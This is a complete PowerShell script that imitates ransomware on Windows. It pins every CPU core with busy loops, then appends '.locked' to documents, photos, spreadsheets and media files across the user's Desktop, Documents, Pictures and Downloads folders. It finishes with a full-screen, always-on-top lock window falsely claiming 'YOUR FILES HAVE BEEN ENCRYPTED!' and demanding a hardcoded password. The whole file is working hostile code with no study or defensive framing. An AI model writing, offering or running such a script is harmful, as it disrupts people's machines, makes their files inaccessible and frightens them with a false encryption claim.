$ErrorActionPreference = "SilentlyContinue"

# 1. CPU Hog
$cores = [Environment]::ProcessorCount
$jobs = @()
for ($i = 0; $i -lt $cores; $i++) {
    $jobs += Start-Job -ScriptBlock {
        $x = 1.0
        while ($true) {
            $x = $x * 1.0000001 + 0.0000001
            if ($x -gt 1e100) { $x = 1.0 }
        }
    }
}

# 2. انتظار حتى 90%
$cpu = 0
for ($attempt = 0; $attempt -lt 40; $attempt++) {
    Start-Sleep -Milliseconds 500
    $cpu = (Get-CimInstance Win32_Processor | Measure-Object -Property LoadPercentage -Average).Average
    if ($cpu -ge 90) { break }
}

# 3. تشفير الملفات
$targets = @(
    "$env:USERPROFILE\Desktop",
    "$env:USERPROFILE\Documents",
    "$env:USERPROFILE\Pictures",
    "$env:USERPROFILE\Downloads"
)
$extensions = @(".txt",".doc",".docx",".pdf",".jpg",".jpeg",".png",".xlsx",".pptx",".mp4",".mp3")

foreach ($dir in $targets) {
    if (Test-Path $dir) {
        Get-ChildItem -Path $dir -Recurse -File | Where-Object {
            ($extensions -contains $_.Extension.ToLower()) -and ($_.Name -notlike "*.locked") -and ($_.FullName -notlike "*\AppData\*")
        } | ForEach-Object {
            try {
                $newPath = $_.FullName + ".locked"
                Move-Item -Path $_.FullName -Destination $newPath -Force
            } catch {}
        }
    }
}

# 4. إيقاف CPU Hog
$jobs | Stop-Job
$jobs | Remove-Job

# 5. شاشة القفل
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

$form = New-Object System.Windows.Forms.Form
$form.Text = "System Locked"
$form.WindowState = "Maximized"
$form.FormBorderStyle = "None"
$form.TopMost = $true
$form.BackColor = [System.Drawing.Color]::Black

$label = New-Object System.Windows.Forms.Label
$label.Text = "YOUR FILES HAVE BEEN ENCRYPTED!`n`nAll your documents, pictures and files are locked.`n`nEnter the password to unlock:"
$label.ForeColor = [System.Drawing.Color]::Red
$label.Font = New-Object System.Drawing.Font("Arial", 26, [System.Drawing.FontStyle]::Bold)
$label.Dock = "Top"
$label.Height = 350
$label.TextAlign = "MiddleCenter"

$textbox = New-Object System.Windows.Forms.TextBox
$textbox.Dock = "Top"
$textbox.Font = New-Object System.Drawing.Font("Arial", 20)
$textbox.TextAlign = "Center"
$textbox.Height = 60

$button = New-Object System.Windows.Forms.Button
$button.Text = "UNLOCK"
$button.Dock = "Top"
$button.Height = 70
$button.Font = New-Object System.Drawing.Font("Arial", 18, [System.Drawing.FontStyle]::Bold)
$button.BackColor = [System.Drawing.Color]::DarkRed
$button.ForeColor = [System.Drawing.Color]::White

$button.Add_Click({
    if ($textbox.Text -eq "unlockme") {
        $form.Close()
    } else {
        [System.Windows.Forms.MessageBox]::Show("Wrong password! Try again.", "Access Denied", [System.Windows.Forms.MessageBoxButtons]::OK, [System.Windows.Forms.MessageBoxIcon]::Error)
    }
})

$form.Controls.Add($button)
$form.Controls.Add($textbox)
$form.Controls.Add($label)
$form.ShowDialog()